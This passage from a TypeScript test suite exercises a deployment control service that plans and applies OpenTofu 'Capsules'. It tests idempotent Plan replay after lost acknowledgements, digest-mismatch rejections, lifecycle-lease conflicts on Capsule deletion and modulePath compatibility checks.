  await controlJson({ ...otherSession, method: "POST", path, body: { resume: intent } }, 409);
  await controlJson({
    ...freshSession, method: "POST", path,
    body: { resume: { ...intent, authorityGuard: body.expected.authorityGuard } },
  }, 409);
  await controlJson({
    ...freshSession, method: "POST", path, body: { resume: intent, variablePatch: body.variablePatch },
  }, 400);
  expect(await planCount()).toBe(1);

  const resumed = await controlJson<CapsuleConfigurationPlanResponse>({
    ...freshSession, method: "POST", path, body: { resume: intent },
  }, 201);
  expect(resumed.configurationPlan).toMatchObject({
    targetInstallConfigId: rebound.installConfigId, replayed: false,
  });
  const repeated = await controlJson<CapsuleConfigurationPlanResponse>({
    ...freshSession, method: "POST", path, body: { resume: intent },
  }, 200);
  expect(repeated.configurationPlan).toEqual({ ...resumed.configurationPlan, replayed: true });
  const originalRetry = await controlJson<CapsuleConfigurationPlanResponse>({
    ...session, method: "POST", path,
    headers: { "idempotency-key": "configuration-plan-resume-from-current-target-v1" },
    body,
  }, 200);
  expect(originalRetry.configurationPlan).toEqual(repeated.configurationPlan);
  expect(await configurationAuthoritySnapshot(fixture)).toMatchObject({
    executionAuthorityEpoch: rebound.executionAuthorityEpoch,
    installConfigId: rebound.installConfigId,
    providerBindingSetDigest: rebound.providerBindingSetDigest,
  });
  expect(await planCount()).toBe(2);
  expect((await fixture.operations.listRuns(fixture.seeded.workspace.id))
    .filter((run) => run.type === "apply")).toHaveLength(0);
  expect(fixture.runner.planJobs).toHaveLength(2);
  const closed = await controlJson<typeof context>({ ...session, method: "GET", path: capsulePath }, 200);
  expect(closed.installConfigReAdoption.configurationPlanResumable).toBeUndefined();
});

test("configuration Plan does not create a missing Plan after rebind ACK loss across a resumed Workspace epoch", async () => {
  const { database, fixture: routeFixture } = await d1ConfigurationPlanRouteFixture(
    "configuration-plan-lost-rebind-management-epoch",
  );
  const { fixture, path, body } = routeFixture;
  const before = await configurationAuthoritySnapshot(fixture);
  const capsules = fixture.operations.capsules as unknown as {
    rebindInstallConfig: typeof fixture.operations.capsules.rebindInstallConfig;
  };
  const original = capsules.rebindInstallConfig.bind(fixture.operations.capsules);
  let loseAck = true;
  capsules.rebindInstallConfig = async (...args) => {
    const rebound = await original(...args);
    if (loseAck) {
      loseAck = false;
      throw new OpenTofuControllerError(
        "failed_precondition",
        "simulated rebind acknowledgement loss before Plan",
      );
    }
    return rebound;
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "configuration-plan-lost-rebind-management-epoch-v1" },
        body,
      },
      409,
    );
  } finally {
    capsules.rebindInstallConfig = original;
  }
  expect(loseAck).toBe(false);
  const afterRebind = await configurationAuthoritySnapshot(fixture);
  expect(afterRebind.installConfigId).not.toBe(before.installConfigId);
  expect(afterRebind.executionAuthorityEpoch).toBe(
    before.executionAuthorityEpoch + 1,
  );
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
  const planJobsBeforeRetry = fixture.runner.planJobs.length;

  await resumeD1WorkspaceAtEpoch3(database, fixture);

  const rejected = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-lost-rebind-management-epoch-v1" },
      body,
    },
    409,
  );
  expect(rejected.error).toBeDefined();
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(afterRebind);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
  expect(fixture.runner.planJobs).toHaveLength(planJobsBeforeRetry);
});

test("configuration Plan replays the persisted Plan after its acknowledgement is lost", async () => {
  const { database, fixture: routeFixture } = await d1ConfigurationPlanRouteFixture(
    "configuration-plan-lost-plan",
  );
  const { fixture, path, body } = routeFixture;
  const original = fixture.operations.createCapsulePlan.bind(
    fixture.operations,
  );
  let loseAck = true;
  const operations = fixture.operations as unknown as {
    createCapsulePlan: typeof fixture.operations.createCapsulePlan;
  };
  operations.createCapsulePlan = async (capsuleId, options) => {
    const created = await original(capsuleId, options);
    if (loseAck) {
      loseAck = false;
      throw new OpenTofuControllerError(
        "failed_precondition",
        "simulated Plan persistence acknowledgement loss",
      );
    }
    return created;
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "configuration-plan-lost-plan-v1" },
        body,
      },
      409,
    );
  } finally {
    operations.createCapsulePlan = original;
  }
  const source = await fixture.deployStore.getSource(
    fixture.seeded.capsule.sourceId,
  );
  if (!source) throw new Error("fixture Source is missing");
  await fixture.deployStore.putSource({
    ...source,
    status: "disabled",
    updatedAt: "2026-09-04T00:00:00.001Z",
  });
  const authorityBeforeReplay = await configurationAuthoritySnapshot(fixture);
  const planJobsBeforeReplay = fixture.runner.planJobs.length;
  await resumeD1WorkspaceAtEpoch3(database, fixture);
  const recovered = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-lost-plan-v1" },
      body,
    },
    200,
  );
  expect(recovered.configurationPlan.replayed).toBe(true);
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(
    authorityBeforeReplay,
  );
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(1);
  expect(fixture.runner.planJobs).toHaveLength(planJobsBeforeReplay);
});

test("configuration Plan refuses an unmarked generic InstallConfig before planning", async () => {
  const fixture = await reAdoptionRouteFixture("configuration-plan-unmarked", {
    genericDefault: true,
  });
  const current = await fixture.operations.capsules.getInstallConfig(
    fixture.seeded.capsule.installConfigId,
  );
  await fixture.operations.capsules.putInstallConfig({
    ...current,
    modulePath: "deploy/opentofu/cloudflare",
    internal: { reason: "per_install_overrides" },
  });
  const authorityGuard = await readReAdoptionGuard(fixture);
  const mismatch = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly reason?: string };
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path:
        `/api/v1/capsules/${fixture.seeded.capsule.id}/configuration-plans`,
      headers: { "idempotency-key": "configuration-plan-unmarked-v1" },
      body: {
        variablePatch: { set: {}, remove: [] },
        providerBindings: [],
        interfaceBlueprints: [],
        expected: { authorityGuard },
      },
    },
    409,
  );
  expect(mismatch.error).toMatchObject({
    code: "failed_precondition",
    details: { reason: "capsule_configuration_identity_conflict" },
  });
  expect(
    await fixture.operations.listRuns(fixture.seeded.workspace.id),
  ).toHaveLength(0);
  expect(
    (await fixture.operations.capsules.getCapsule(fixture.seeded.capsule.id))
      .installConfigId,
  ).toBe(current.id);
});

test("generic configuration follows an applied source revision when the declaration digest is unchanged", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-generic-source-revision",
  );
  const revisedSnapshot = await applyRevisedSourceSnapshot(
    fixture,
    "configuration-plan-generic-source-revision",
  );
  const beforePlanCount = (
    await fixture.operations.listRuns(fixture.seeded.workspace.id)
  ).filter((run) => run.type === "plan").length;
  const response = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: {
        "idempotency-key": "configuration-plan-generic-source-revision-v1",
      },
      body: {
        ...body,
        variablePatch: {
          set: { public_url: "https://revision-configured.takosumi.test" },
          remove: [],
        },
        expected: { authorityGuard: await readReAdoptionGuard(fixture) },
      },
    },
    201,
  );
  const successor = await fixture.operations.capsules.getInstallConfig(
    response.configurationPlan.targetInstallConfigId,
  );
  expect(response.configurationPlan.sourceSnapshotId).toBe(revisedSnapshot.id);
  expect(successor.internal?.genericOpenTofuSourceSnapshotId).toBe(
    revisedSnapshot.id,
  );
  expect(successor.internal?.genericOpenTofuVariableContractDigest).toBe(
    (
      await fixture.operations.capsules.getInstallConfig(
        fixture.seeded.capsule.installConfigId,
      )
    ).internal?.genericOpenTofuVariableContractDigest,
  );
  expect(successor.variableMapping.public_url).toBe(
    "https://revision-configured.takosumi.test",
  );
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(beforePlanCount + 1);
});

test("generic configuration rejects an applied source revision whose declaration digest changed", async () => {
  const { fixture, path, body } = await configurationPlanRouteFixture(
    "configuration-plan-generic-source-revision-changed",
  );
  fixture.runner.readCapsuleSourceFiles = (job) => {
    fixture.runner.capsuleSourceFileJobs.push(job);
    return Promise.resolve([
      {
        path: "main.tf",
        text: `
variable "renamed_url" { type = string }
terraform {
  required_providers {
    cloudflare = { source = "cloudflare/cloudflare" }
  }
}
output "launch_url" { value = var.renamed_url }
`,
      },
    ]);
  };
  await applyRevisedSourceSnapshot(
    fixture,
    "configuration-plan-generic-source-revision-changed",
  );
  const before = await configurationAuthoritySnapshot(fixture);
  const beforePlanCount = (
    await fixture.operations.listRuns(fixture.seeded.workspace.id)
  ).filter((run) => run.type === "plan").length;

  const rejected = await controlJson<{
    readonly error: { readonly code: string; readonly details?: { reason?: string } };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: {
        "idempotency-key":
          "configuration-plan-generic-source-revision-changed-v1",
      },
      body: {
        ...body,
        expected: { authorityGuard: await readReAdoptionGuard(fixture) },
      },
    },
    409,
  );
  expect(rejected.error).toMatchObject({
    code: "failed_precondition",
    details: {
      reason: "capsule_configuration_generic_authority_digest_mismatch",
    },
  });
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(beforePlanCount);
});

test("marked generic configuration without a manifest requires and uses its exact compatibility declaration", async () => {
  const fixture = await reAdoptionRouteFixture("configuration-plan-generic-no-manifest", {
    genericDefault: true,
  });
  const current = await fixture.operations.capsules.getInstallConfig(
    fixture.seeded.capsule.installConfigId,
  );
  await fixture.operations.capsules.putInstallConfig({
    ...current,
    modulePath: "deploy/opentofu/cloudflare",
    internal: {
      reason: "per_install_overrides",
      genericOpenTofuVariableContractDigest: `sha256:${"8".repeat(64)}`,
      genericOpenTofuSourceSnapshotId: fixture.seeded.snapshot.id,
    },
  });
  const sourceSnapshot = await fixture.operations.getSourceSnapshot(
    fixture.seeded.snapshot.id,
  );
  await fixture.deployStore.putSourceSnapshot({
    ...sourceSnapshot,
    repositoryManifest: { status: "absent" },
  });
  const authorityGuard = await readReAdoptionGuard(fixture);
  const path =
    `/api/v1/capsules/${fixture.seeded.capsule.id}/configuration-plans`;
  let baseBody = {
    providerBindings: [],
    interfaceBlueprints: [],
    expected: { authorityGuard },
  };
  const contractMismatch = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly reason?: string };
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-generic-patch-v1" },
      body: {
        ...baseBody,
        variablePatch: { set: {}, remove: [] },
      },
    },
    409,
  );
  expect(contractMismatch.error).toMatchObject({
    code: "failed_precondition",
    details: {
      reason: "capsule_configuration_generic_authority_digest_mismatch",
    },
  });
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(0);
  expect(
    (await fixture.operations.capsules.getCapsule(fixture.seeded.capsule.id))
      .installConfigId,
  ).toBe(current.id);

  await fixture.operations.capsules.putInstallConfig({
    ...current,
    modulePath: "deploy/opentofu/cloudflare",
    internal: {
      reason: "per_install_overrides",
      genericOpenTofuVariableContractDigest:
        await testGenericOpenTofuVariableContractDigest(
          [
            {
              name: "public_url",
              source: { kind: "user" },
              type: "string",
              required: true,
              label: { ja: "公開URL", en: "Public URL" },
            },
          ],
          "deploy/opentofu/cloudflare",
        ),
      genericOpenTofuSourceSnapshotId: fixture.seeded.snapshot.id,
    },
  });
  baseBody = {
    ...baseBody,
    expected: { authorityGuard: await readReAdoptionGuard(fixture) },
  };
  const planned = await controlJson<CapsuleConfigurationPlanResponse>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "configuration-plan-generic-empty-v1" },
      body: {
        ...baseBody,
        variablePatch: {
          set: { public_url: "https://configured.takosumi.test" },
          remove: [],
        },
      },
    },
    201,
  );
  expect(planned.configurationPlan.replayed).toBe(false);
  expect(planned.configurationPlan.planRunId).toMatch(/^plan_[0-9a-f]{16}$/u);
  expect(
    (
      await fixture.operations.capsules.getInstallConfig(
        planned.configurationPlan.targetInstallConfigId,
      )
    ).variableMapping.public_url,
  ).toBe("https://configured.takosumi.test");
  expect(
    (await fixture.operations.listRuns(fixture.seeded.workspace.id)).filter(
      (run) => run.type === "plan",
    ),
  ).toHaveLength(1);
});

function storeEligibleInstallConfig(url: string) {
  return {
    sourceSelector: { url, path: "legacy/policy-path" },
    store: {
      source: { url, path: "legacy/store-path" },
      order: 1,
      surface: "service",
      kind: "application",
      provider: "portable",
      suggestedName: "test-app",
      badge: { ja: "App", en: "App" },
      name: { ja: "Test app", en: "Test app" },
      description: { ja: "Fixture", en: "Fixture" },
    },
  };
}

async function seedQueuedNoStateCapsuleApply(
  store: InMemoryOpenTofuControlStore,
  input: {
    readonly workspaceId: string;
    readonly capsuleId: string;
    readonly planRunId: string;
    readonly applyRunId: string;
    readonly environment?: string;
  },
) {
  const seeded = await seedCapsuleModel(store, {
    workspaceId: input.workspaceId,
    capsuleId: input.capsuleId,
    sourceId: `src_${input.capsuleId}`,
    snapshotId: `snap_${input.capsuleId}`,
    installConfigId: `cfg_${input.capsuleId}`,
    environment: input.environment ?? "production",
  });
  const capsule = {
    ...seeded.capsule,
    installingPrincipalId: "user_test",
  };
  await store.putCapsule(capsule);
  const inputs = {
    planRunId: input.planRunId,
    variables: {},
    generatedRoot: {
      files: { "main.tf": 'module "child" { source = "./module" }' },
      moduleFiles: [{ path: "main.tf", text: "# fixture module" }],
    },
  } as const;
  const planRun: PlanRun = {
    id: input.planRunId,
    workspaceId: capsule.workspaceId,
    capsuleId: capsule.id,
    capsuleContext: {
      workspaceId: capsule.workspaceId,
      capsuleId: capsule.id,
      environment: capsule.environment,
    },
    capsuleCurrentStateVersionId: null,
    source: {
      kind: "git",
      url: seeded.source.url,
      commit: seeded.snapshot.resolvedCommit,
    },
    sourceSnapshotId: seeded.snapshot.id,
    sourceDigest: "sha256:source",
    operation: "create",
    runnerProfileId: "opentofu-default",
    variablesDigest: await stableJsonDigest(inputs.variables),
    executionInputsDigest: await stableJsonDigest(
      planRunExecutionInputsDigestMaterial(inputs),
    ),
    requiredProviders: [],
    status: "succeeded",
    policy: { status: "passed", reasons: [], checkedAt: 1 },
    policyDecisionDigest: "sha256:policy",
    planDigest: PLAN_DIGEST,
    planArtifact: {
      kind: "runner-local",
      ref: `runner-local://plan/${input.planRunId}`,
      digest: PLAN_DIGEST,
    },
    baseStateGeneration: 0,
    auditEvents: [],
    createdAt: 1,
    updatedAt: 1,
  };
  const management = await store.getWorkspaceManagement(capsule.workspaceId);
  if (!management || management.managementState !== "active") {
    throw new Error(`${capsule.workspaceId}: Workspace management is not active`);
  }
  const expectedWorkspaceManagementAuthority = {
    workspaceId: management.workspaceId,
    managementState: "active" as const,
    managementEpoch: management.managementEpoch,
  };
  await store.preparePlanRun({
    run: planRun,
    inputs,
    expectedWorkspaceManagementAuthority,
  });
  const applyRun: ApplyRun = {
    id: input.applyRunId,
    planRunId: planRun.id,
    workspaceId: capsule.workspaceId,
    capsuleId: capsule.id,
    operation: "create",
    runnerProfileId: "opentofu-default",
    status: "queued",
    expected: applyExpectedGuardFromPlanRun(planRun),
    stateBackend: { kind: "managed", ref: "state" } as never,
    stateLock: { status: "pending", backendRef: "state" },
    auditEvents: [],
    createdAt: 1,
    updatedAt: 1,
  };
  const admitted = await store.beginApplyRun(
    applyRun,
    expectedWorkspaceManagementAuthority,
    capsuleApplyRunAdmissionFence(
      capsule,
      await store.getCapsuleExecutionAuthorityEpoch(capsule.id) ?? 1,
    ),
  );
  if (admitted.status !== "created") {
    throw new Error(`${input.applyRunId}: Apply admission returned ${admitted.status}`);
  }
  return { capsule, planRun, applyRun };
}

function applyRunner(input: {
  readonly jobs: OpenTofuApplyJob[];
  readonly apply?: (job: OpenTofuApplyJob) => Promise<OpenTofuApplyResult>;
}): OpenTofuRunner {
  return {
    plan: () => Promise.reject(new Error("not used")),
    apply: async (job) => {
      input.jobs.push(job);
      const result = input.apply
        ? await input.apply(job)
        : {
            outputs: {},
            stateDigest: STATE_DIGEST,
            rawOutputRef: job.rawOutputRef,
          };
      return {
        ...result,
        executionEvidence:
          result.executionEvidence ?? fixtureExecutionEvidence(job, "apply"),
      };
    },
  };
}

test("default service coordination returns 409 while provider Apply holds the Capsule lease", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  let applyEntered!: () => void;
  const entered = new Promise<void>((resolve) => {
    applyEntered = resolve;
  });
  let releaseApply!: () => void;
  const held = new Promise<void>((resolve) => {
    releaseApply = resolve;
  });
  const applyJobs: OpenTofuApplyJob[] = [];
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: applyRunner({
      jobs: applyJobs,
      apply: async (job) => {
        applyEntered();
        await held;
        return {
          outputs: {},
          stateDigest: STATE_DIGEST,
          rawOutputRef: job.rawOutputRef,
        };
      },
    }),
    executionEvidenceAuthority: FIXTURE_EXECUTION_EVIDENCE_AUTHORITY,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedQueuedNoStateCapsuleApply(deployStore, {
    workspaceId: "ws_abandon_apply_first",
    capsuleId: "cap_abandon_apply_first",
    planRunId: "plan_abandon_apply_first",
    applyRunId: "apply_abandon_apply_first",
  });
  const applying = operations.dispatchQueuedRun({
    action: "apply",
    runId: seeded.applyRun.id,
    workspaceId: seeded.capsule.workspaceId,
  });
  await entered;

  let response: Response | undefined;
  try {
    const built = request(
      "DELETE",
      `/api/v1/capsules/${seeded.capsule.id}`,
      { cookie },
    );
    response = await handleControlRoute({
      request: built.request,
      url: built.url,
      store: accountStore,
      operations,
    });
    expect(response?.status).toBe(409);
    expect(await response?.json()).toMatchObject({
      error: {
        code: "failed_precondition",
        details: { reason: "capsule_lifecycle_busy" },
      },
    });
    expect((await deployStore.getCapsule(seeded.capsule.id))?.status).toBe(
      "pending",
    );
  } finally {
    releaseApply();
    await applying;
  }

  expect(applyJobs).toHaveLength(1);
  expect((await deployStore.getCapsule(seeded.capsule.id))?.status).toBe(
    "active",
  );
});

test("queued Apply prevents abandonment before acquiring the Capsule lifecycle lease", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const innerCoordination = new InMemoryCapsuleCoordination();
  const acquiredScopes: string[] = [];
  const coordination: CapsuleCoordination = {
    acquireLease: async (input) => {
      acquiredScopes.push(input.scope);
      return await innerCoordination.acquireLease(input);
    },
    renewLease: (input) => innerCoordination.renewLease(input),
    releaseLease: (input) => innerCoordination.releaseLease(input),
  };
  const applyJobs: OpenTofuApplyJob[] = [];
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: applyRunner({ jobs: applyJobs }),
    executionEvidenceAuthority: FIXTURE_EXECUTION_EVIDENCE_AUTHORITY,
    capsuleCoordination: coordination,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedQueuedNoStateCapsuleApply(deployStore, {
    workspaceId: "ws_abandon_first",
    capsuleId: "cap_abandon_first",
    planRunId: "plan_abandon_first",
    applyRunId: "apply_abandon_first",
    environment: "preview",
  });
  const binding = await deployStore.getProviderBindingSetByCapsule(
    seeded.capsule.id,
    seeded.capsule.environment,
  );
  expect(binding).toBeDefined();

  const response = await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "DELETE",
      path: `/api/v1/capsules/${seeded.capsule.id}`,
    },
    409,
  );
  expect(response).toMatchObject({
    error: {
      code: "failed_precondition",
      details: { reason: "capsule_lifecycle_busy" },
    },
  });
  expect(acquiredScopes).toEqual([
    `capsule:${seeded.capsule.id}:${seeded.capsule.environment}`,
  ]);
  expect(await deployStore.getCapsule(seeded.capsule.id)).toEqual(seeded.capsule);
  expect(await deployStore.getProviderBindingSetByCapsule(
    seeded.capsule.id,
    seeded.capsule.environment,
  )).toEqual(binding);

  await operations.dispatchQueuedRun({
    action: "apply",
    runId: seeded.applyRun.id,
    workspaceId: seeded.capsule.workspaceId,
  });

  expect(applyJobs).toHaveLength(1);
  expect((await deployStore.getApplyRun(seeded.applyRun.id))?.status).toBe(
    "succeeded",
  );
  expect((await deployStore.getCapsule(seeded.capsule.id))?.status).toBe(
    "active",
  );
});

test("no-state Capsule DELETE rejects any runtime effect but permits pre-dispatch failure", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
  });
  const unknown = await seedQueuedNoStateCapsuleApply(deployStore, {
    workspaceId: "ws_abandon_unknown",
    capsuleId: "cap_abandon_unknown",
    planRunId: "plan_abandon_unknown",
    applyRunId: "apply_abandon_unknown",
  });
  await deployStore.putApplyRun({
    ...unknown.applyRun,
    status: "failed",
    startedAt: 2,
    finishedAt: 3,
    updatedAt: 3,
    auditEvents: [
      {
        id: "audit_abandon_unknown",
        type: "apply.failed",
        at: 3,
        data: { providerDispatched: true },
      },
    ],
  });

  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "DELETE",
      path: `/api/v1/capsules/${unknown.capsule.id}`,
    },
    409,
  );
  expect((await deployStore.getCapsule(unknown.capsule.id))?.status).toBe(
    "pending",
  );

  const preDispatch = await seedQueuedNoStateCapsuleApply(deployStore, {
    workspaceId: "ws_abandon_predispatch",
    capsuleId: "cap_abandon_predispatch",
    planRunId: "plan_abandon_predispatch",
    applyRunId: "apply_abandon_predispatch",
  });
  await deployStore.putApplyRun({
    ...preDispatch.applyRun,
    status: "failed",
    startedAt: 4,
    finishedAt: 5,
    updatedAt: 5,
    auditEvents: [],
  });

  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "DELETE",
      path: `/api/v1/capsules/${preDispatch.capsule.id}`,
    },
    202,
  );
  expect((await deployStore.getCapsule(preDispatch.capsule.id))?.status).toBe(
    "destroyed",
  );

  const safe = await seedQueuedNoStateCapsuleApply(deployStore, {
    workspaceId: "ws_abandon_safe",
    capsuleId: "cap_abandon_safe",
    planRunId: "plan_abandon_safe",
    applyRunId: "apply_abandon_safe",
  });
  await deployStore.putApplyRun({
    ...safe.applyRun,
    status: "succeeded",
    startedAt: 6,
    finishedAt: 7,
    updatedAt: 7,
    auditEvents: [],
  });

  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "DELETE",
      path: `/api/v1/capsules/${safe.capsule.id}`,
    },
    409,
  );
  expect((await deployStore.getCapsule(safe.capsule.id))?.status).toBe(
    "pending",
  );
});

test("compatibility check refuses a repository-relative modulePath for a path-scoped snapshot with one contract diagnostic", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const runner = recordingRunner();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_compat_module_path_scope",
    capsuleId: "cap_compat_module_path_scope",
    installConfigId: "icfg_compat_module_path_scope",
    installConfig: { modulePath: "." },
  });
  // A Source registered at `defaultPath: "deploy/takoform"` captures exactly
  // that subtree, so the snapshot archive root already IS the repository path
  // the caller wants to install.
  const scopedSource = await deployStore.getSource(seeded.source.id);
  if (!scopedSource) throw new Error("fixture Source is missing");
  await deployStore.putSource({
    ...scopedSource,
    defaultPath: "deploy/takoform",
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    path: "deploy/takoform",
    repositoryModules: {
      status: "ready",
      scopePath: "deploy/takoform",
      modules: [
        { path: ".", providerPackages: [], rootProviderRequirements: [] },
      ],
    },
  });

  const contractRefusal = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly message: string;
      readonly details?: { readonly diagnosticCode?: string };
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "repo-default",
        compileInstallUx: true,
        modulePath: "deploy/takoform",
      },
    },
    400,
  );
  expect(contractRefusal.error).toMatchObject({
    code: "repository_install_ux_invalid",
    details: {
      diagnosticCode: "repository_install_ux_module_path_repository_relative",
    },
  });
  expect(contractRefusal.error.message).toContain("deploy/takoform");

  // The same wrong coordinate without the repository install UX preflight is a
  // caller-input refusal too. A path the snapshot cannot contain must never be
  // reported as an inspection-runner failure.
  const plainRefusal = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly message: string;
      readonly details?: { readonly diagnosticCode?: string };
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        modulePath: "deploy/takoform",
      },
    },
    400,
  );
  expect(plainRefusal.error).toMatchObject({
    code: "invalid_argument",
    details: {
      diagnosticCode: "repository_install_ux_module_path_repository_relative",
    },
  });
  expect(runner.capsuleSourceFileJobs).toHaveLength(0);

  // The archive-relative coordinate for the same snapshot still resolves.
  const accepted = await controlJson<{
    readonly report: { readonly level: string; readonly modulePath: string };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "repo-default",
        compileInstallUx: true,
        modulePath: ".",
      },
    },
    201,
  );
  expect(accepted.report.level).toBe("ready");
  expect(accepted.report.modulePath).toBe(".");
});

test("repository preflight resolves the sole indexed module before exact compatibility while manual Git keeps explicit modulePath", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const runner = recordingRunner();
  const repositoryUrl =
    "https://git.example.com/example/repository-default.git";
  const hostPolicy = {
    id: "cfg_repo_default_host_policy",
    name: "repo-default-host-policy",
    sourceSelector: {
      url: "https://git.example.com/example/repository-default/",
      path: ".",
    },
    store: {
      source: { url: repositoryUrl, path: "." },
      order: 1,
      surface: "service",
      kind: "application",
      provider: "portable",
      suggestedName: "repo-default",
      badge: { ja: "追加", en: "Install" },
      name: { ja: "既定", en: "Default" },
      description: { ja: "既定", en: "Default" },
    },
    sourceBuild: {
      commands: [{ argv: ["bun", "install", "--frozen-lockfile"] }],
      outputs: ["node_modules/.ready"],
    },
    lifecycleActions: [
      {
        apiVersion: "takosumi.dev/v1alpha1" as const,
        kind: "command" as const,
        id: "repo-default-activate",
        phase: "post_apply" as const,
        executor: "runner" as const,
        command: ["bun", "run", "activate"],
        runnerCapability: "capsule.lifecycle.command.v1",
      },
    ],
    variableMapping: {},
    outputAllowlist: {},
    policy: {
      lifecycleActions: {
        allowedExecutors: ["runner" as const],
        allowedRunnerCapabilities: ["capsule.lifecycle.command.v1"],
      },
    },
    createdAt: "2026-06-06T00:00:00.000Z",
    updatedAt: "2026-06-06T00:00:00.000Z",
  };
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
    operatorInstallConfigs: [hostPolicy],
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_repo_default_preflight",
    capsuleId: "cap_repo_default_seed",
    installConfigId: "icfg_repo_default_base",
    sourceUrl: repositoryUrl,
    installConfig: {
      modulePath: ".",
    },
  });
  const digest = `sha256:${"c".repeat(64)}`;
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryInstallMetadata: {
      status: "present",
      text: JSON.stringify({
        schemaVersion: "tcs.repo/v1",
        name: { ja: "リポジトリ名", en: "Repository name" },
        description: {
          ja: "リポジトリの説明",
          en: "Repository description",
        },
      }),
    },
    repositoryModules: repositoryModules(["deploy/takoform"]),
    repositoryManifest: {
      status: "present",
      digest,
      document: {
